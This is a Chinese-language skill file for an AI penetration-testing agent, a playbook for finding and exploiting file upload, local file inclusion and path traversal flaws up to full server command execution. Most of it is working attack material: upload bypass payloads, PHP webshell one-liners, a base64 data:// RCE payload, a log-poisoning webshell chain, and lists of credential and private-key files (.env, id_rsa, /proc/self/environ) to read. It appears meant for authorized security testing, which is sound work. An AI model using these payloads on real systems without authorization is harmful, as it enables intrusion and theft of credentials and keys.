---
name: web-file-and-path-deep
description: 判断文件上传、文件包含（LFI）、路径穿越是否存在时调用。给出上传绕过矩阵、LFI 到 getshell 的完整链、路径穿越编码表——这条链能直达服务器权限，是"深度优先"最该打穿的方向。
---

# 文件链深挖（上传绕过 / LFI / 路径穿越）

**适用**：意图指向上传点、下载点、含 `file=`/`path=`/`page=`/`template=` 参数的接口，或任何读取文件的接口。

**为什么这条链最值得打穿**：它是**唯一能从 Web 直接拿到服务器执行权限**的常见路径。一旦确认，severity 直接 critical。

---

## 一、上传绕过矩阵（按顺序试，命中即停）

### 1.1 先建立基准

```bash
# 传一个正常文件，确认上传功能可用 + 看返回的文件路径/URL
curl -s -o /tmp/up.json -w "%{http_code}\n" \
  -F "file=@/tmp/normal.jpg" "http://TARGET/api/upload"
cat /tmp/up.json
# 关键：记下返回的文件访问 URL 形态（/uploads/xxx.jpg ? /files?id=123 ?）
```

**必须拿到"上传后如何访问"**，否则后面绕过了也不知道是否执行。

### 1.2 绕过阶梯（10 级，逐级记录结果）

| 级 | 手法 | payload |
|---|---|---|
| 1 | 后缀变体 | `shell.php5` `.phtml` `.pht` `.phar` `.shtml` `.asa` `.cer` |
| 2 | 大小写 | `shell.pHp` `shell.PHP` `shell.Php` |
| 3 | 双后缀 | `shell.php.jpg`（服务器只查最后一个）`shell.jpg.php`（Apache 多后缀解析） |
| 4 | 空字节 | `shell.php%00.jpg` `shell.php\0.jpg`（PHP < 5.3.4） |
| 5 | 分号/空格 | `shell.php;.jpg` `shell.php .jpg` `shell.php::$DATA`（Windows ADS） |
| 6 | Content-Type | 文件名 `.php` 但 `Content-Type: image/jpeg` |
| 7 | magic bytes | `GIF89a;<?php system($_GET[1]);?>` 存为 `.php` |
| 8 | 配置劫持 | 上传 `.htaccess`（`AddType application/x-httpd-php .jpg`）或 `.user.ini`（`auto_prepend_file=x.jpg`） |
| 9 | 竞争上传 | 传 `shell.php`，在删除前的窗口期内访问 |
| 10 | 解析链 | 传 `.zip`/`.phar` + 配合 LFI 用 `phar://` 触发反序列化 |

**magic bytes 速查**：
```
JPEG  FF D8 FF        PNG  89 50 4E 47 0D 0A 1A 0A
GIF   47 49 46 38     PDF  25 50 44 46
ZIP   50 4B 03 04     （DOCX/XLSX/JAR 都是 ZIP）
```

```bash
# 造最小 php 木马（多种伪装）
printf 'GIF89a;\n<?php echo "HIT"; system($_GET[1]); ?>' > /tmp/a.php   # GIF 头
printf '\xFF\xD8\xFF\xE0' > /tmp/b.php; echo '<?php echo "HIT"; ?>' >> /tmp/b.php  # JPEG 头
```

### 1.3 确认标准（三条全满足才算）

```
1. 上传返回成功（200 或含文件路径）
2. 能通过 HTTP 访问到该文件（curl 返回你的特征串 "HIT"）
3. 代码被【执行】而不是被当文本返回（响应里出现 system() 的输出，如 uid=...）
```

只满足 1、2 → 最多算 stored XSS 或任意文件上传，**不算 getshell**，severity 降级。

```bash
# 访问验证
curl -s "http://TARGET/uploads/shell.php?1=id" | grep -E 'uid=|HIT'
```

### 1.4 上传后的其他利用面（拿不到执行时）

```
SVG → 存储型 XSS      : <svg xmlns="http://www.w3.org/2000/svg"><script>alert(document.domain)</script></svg>
HTML  → 钓鱼/CSRF      : 上传 .html 被直接渲染
DOCX 内嵌 XXE          : 解压 DOCX → word/document.xml 注入外部实体 → 重打包
ImageMagick SSRF       : .mvg / .svg 里 fill 'url(http://169.254.169.254/...)'
FFmpeg SSRF via HLS    : .m3u8 里 http:// 引用，视频处理端点会去拉
ZIP slip               : 压缩包里 ../..//var/www/html/shell.php
PDF 生成器 SSRF        : 上传 HTML 转 PDF 的端点，<style>@import url(internal)</style>
```

---

## 二、LFI（本地文件包含）

### 2.1 基础探测

```bash
# 常见参数名
for p in file path page template include view load doc url src; do
  echo "== $p"; curl -s -o /dev/null -w "%{http_code} %{size_download}\n" "http://TARGET/?$p=index"
done

# 基础 payload
?file=../../../../etc/passwd
?file=/etc/passwd
?file=....//....//....//etc/passwd          # 双写绕过滤
?file=..%2f..%2f..%2f..%2fetc%2fpasswd      # URL 编码
?file=..%252f..%252f..%252fetc%252fpasswd   # 双重编码
?file=/etc/passwd%00                        # 空字节截断
```

**判定**：响应里出现 `root:x:0:0` → **确认**。

### 2.2 PHP 伪协议（读源码 / 直接 RCE）

```bash
# 读源码（绕过 php 执行，拿到 base64 后的源码）
?file=php://filter/convert.base64-encode/resource=index.php
?file=php://filter/read=convert.base64-encode/resource=../config.php

# 直接执行（需要 allow_url_include=On）
?file=data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWzFdKTs/Pg==
?file=php://input        （POST body 里放 php 代码）

# 日志投毒（最常用、最稳）
?file=/var/log/nginx/access.log
?file=/var/log/apache2/access.log
?file=/var/log/httpd/access_log
?file=/proc/self/environ
?file=/proc/self/fd/2
```

base64 解码验证：
```bash
curl -s "http://TARGET/?file=php://filter/convert.base64-encode/resource=index.php" | base64 -d | head -30
```

### 2.3 日志投毒 getshell（完整链）

```bash
# 第 1 步：把 php 代码写进 UA（日志会记录 UA）
curl -s -A "<?php system(\$_GET['c']); ?>" "http://TARGET/"

# 第 2 步：包含日志文件
curl -s "http://TARGET/?file=/var/log/nginx/access.log&c=id" | grep -E 'uid='

# 若日志路径未知，先读 /proc 找：
?file=/proc/self/cmdline      （看启动参数，推断服务与路径）
?file=/proc/self/environ      （环境变量，可能有路径）
?file=/proc/self/maps         （内存映射，看加载了什么）
```

**注意**：日志往往有权限限制，也可能因为换行/特殊字符截断。若 UA 被过滤，改注入 `Referer`、`X-Forwarded-For` 或请求路径本身。

### 2.4 读文件优先级（拿到 LFI 后按此顺序）

```
1. /etc/passwd                         确认可读
2. 应用源码（config.php / .env / database.php）  → 数据库凭据、密钥
3. /proc/self/environ                  环境变量（云 key、DB 密码）
4. ~/.ssh/id_rsa                       私钥 → SSH 登录
5. /var/log/*                          日志（投毒）
6. /etc/shadow                         权限（一般读不到）
7. 应用的 session 文件                 劫持他人会话
```

若应用源码可读 → **优先去读源码找数据库配置**，这比硬打注入更快拿到数据。

---

## 三、路径穿越（下载/导出接口）

```bash
# 基础
/download?file=../../../../etc/passwd
/export?name=../../../etc/passwd
/static/..%2f..%2f..%2fetc%2fpasswd
/api/file?path=....//....//etc/passwd

# 编码矩阵（逐个试）
..%2f..%2f          ..%252f..%252f      （双重编码）
..%c0%af..%c0%af                          （Unicode 超长编码）
..%5c..%5c                                （反斜杠，Windows）
%2e%2e%2f%2e%2e%2f                        （全编码）
....//....//                              （双写去 ../ 过滤）
..;/..;/                                  （Tomcat 分号绕过）
```

**Windows 特有**：
```
..\..\..\windows\win.ini
C:\windows\system32\drivers\etc\hosts
\\?\C:\windows\win.ini        （长路径绕过）
shell.php::$DATA              （ADS）
```

**判定**：读到目标文件内容 → 确认。仅返回 404/500 → 换编码级继续。

---

## 四、取证与写回

```
vulnclass:
  upload      → 文件上传（能执行则 critical）
  lfi         → 本地文件包含
  path-trav   → 路径穿越
  rce         → 已经从上传/LFI 拿到命令执行

severity:
  critical → getshell / 命令执行 / 读到数据库凭据 / 读到私钥
  high     → 读到应用源码、配置文件、其他敏感文件
  medium   → 仅能读 /etc/passwd 等公共文件
  low      → 仅能确认路径穿越存在但读不到内容
```

**证据链（上传类）**：
```
traffic_refs = [
  {role:"baseline", note:"上传正常 jpg 的请求与返回路径"},
  {role:"proof",    note:"上传 .php 后的请求 + 返回的可访问 URL"},
  {role:"verification", note:"访问该 URL 并拿到命令执行输出（uid=...）"}
]
```

**证据链（LFI 类）**：
```
traffic_refs = [
  {role:"proof", note:"?file=../../etc/passwd 的请求与 root:x:0:0 响应"}
]
```

排除时：
```
record_fact(
  summary="<接口> 未发现文件包含/穿越",
  detail="试过 ../ 的 8 种编码变体、%00 截断、双写 ....//、php://filter 伪协议；上传点试了 10 类后缀绕过与 3 种 magic bytes，均返回失败或无法访问",
  evidence="最后一组命令 + 状态码",
  confidence="inferred"
)
```

---

## 五、完成定义

- [ ] 上传点：已确认"上传后如何访问"，绕过阶梯至少试到第 7 级
- [ ] 上传确认标准：访问到文件 **且** 代码被执行（不只是能下载）
- [ ] LFI：基础穿越 + 4 种编码 + 伪协议 + 日志路径都试过
- [ ] 拿到 LFI 后：按"读文件优先级"至少读到第 2 层（源码/配置）
- [ ] 路径穿越：编码矩阵至少试 5 种
- [ ] 确认 → `report_finding` 带完整证据链（上传类需 baseline+proof+verification 三条）
- [ ] 排除 → `record_fact` 列明试过的手法
